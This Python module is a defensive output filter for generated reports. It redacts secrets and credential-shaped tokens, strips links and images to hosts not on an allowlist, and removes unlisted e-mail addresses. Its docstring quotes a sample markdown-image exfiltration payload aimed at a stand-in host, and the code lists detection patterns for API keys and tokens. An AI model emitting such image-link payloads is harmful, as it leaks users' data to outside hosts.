"""Layer 5 — output filtering.

Applied to every report before it is stored, displayed, emailed or exported:

* exact-match redaction of configured secret values (API keys, session key, env secrets),
* pattern redaction of credential-shaped strings,
* removal of links / images whose host is not on policy.link_allowlist (blocks
  markdown-image exfiltration such as ![x](https://evil.test/?d=<data>)),
* redaction of e-mail addresses that are not on the recipient allowlist,
* removal of quarantine markers' surrounding instruction residue.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field

from ..config import Policy
import fnmatch
from .egress import host_allowed

_SECRET_PATTERNS = [
    re.compile(r"nvapi-[A-Za-z0-9_-]{20,}"),
    re.compile(r"sk-(ant-|proj-)?[A-Za-z0-9_-]{20,}"),
    re.compile(r"tskey-[A-Za-z0-9-]{10,}"),
    re.compile(r"AIza[0-9A-Za-z_-]{30,}"),
    re.compile(r"AKIA[0-9A-Z]{16}"),
    re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"),
    re.compile(r"\b\d{8,10}:AA[A-Za-z0-9_-]{30,}\b"),  # telegram bot token shape
]
_MD_LINK = re.compile(r"(!?)\[([^\]]*)\]\(\s*([^)\s]+)[^)]*\)")
_BARE_URL = re.compile(r"(?<![(\[])\bhttps?://[^\s)>\]]+", re.I)
_EMAIL = re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,24}")


@dataclass
class FilterResult:
    text: str
    events: list[dict] = field(default_factory=list)


def filter_output(text: str, policy: Policy, secrets: list[str], enabled: bool = True,
                  allowed_emails: set[str] = frozenset()) -> FilterResult:
    if not enabled:
        return FilterResult(text, [])
    events: list[dict] = []
    out = text or ""

    for s in secrets:
        if s and s in out:
            out = out.replace(s, "[REDACTED SECRET]")
            events.append({"rule": "secret_exact"})
    for rx in _SECRET_PATTERNS:
        if rx.search(out):
            out = rx.sub("[REDACTED CREDENTIAL]", out)
            events.append({"rule": "secret_pattern", "pattern": rx.pattern[:24]})

    def _link(m: re.Match) -> str:
        bang, label, url = m.group(1), m.group(2), m.group(3)
        if url.startswith("#") or host_allowed(url, policy.link_allowlist):
            return m.group(0)
        events.append({"rule": "image_exfil_blocked" if bang else "link_blocked", "url": url[:120]})
        return f"{label} [link removed: untrusted host]" if label and not bang else "[image removed: untrusted host]"

    out = _MD_LINK.sub(_link, out)

    def _bare(m: re.Match) -> str:
        url = m.group(0)
        if host_allowed(url, policy.link_allowlist):
            return url
        events.append({"rule": "url_blocked", "url": url[:120]})
        return "[url removed: untrusted host]"

    out = _BARE_URL.sub(_bare, out)

    def _mail(m: re.Match) -> str:
        if m.group(0).lower() in allowed_emails or any(
                fnmatch.fnmatchcase(m.group(0).lower(), p) for p in policy.email.get("recipient_allowlist", [])):
            return m.group(0)
        events.append({"rule": "email_redacted"})
        return "[email removed]"

    out = _EMAIL.sub(_mail, out)
    # stray template braces other than the four PHI placeholders are removed
    out = re.sub(r"\{\{(?!PATIENT_NAME\}\}|MEMBER_ID\}\}|DOB\}\}|CLAIM_NO\}\})[^}]{0,40}\}\}", "", out)
    return FilterResult(out, events)
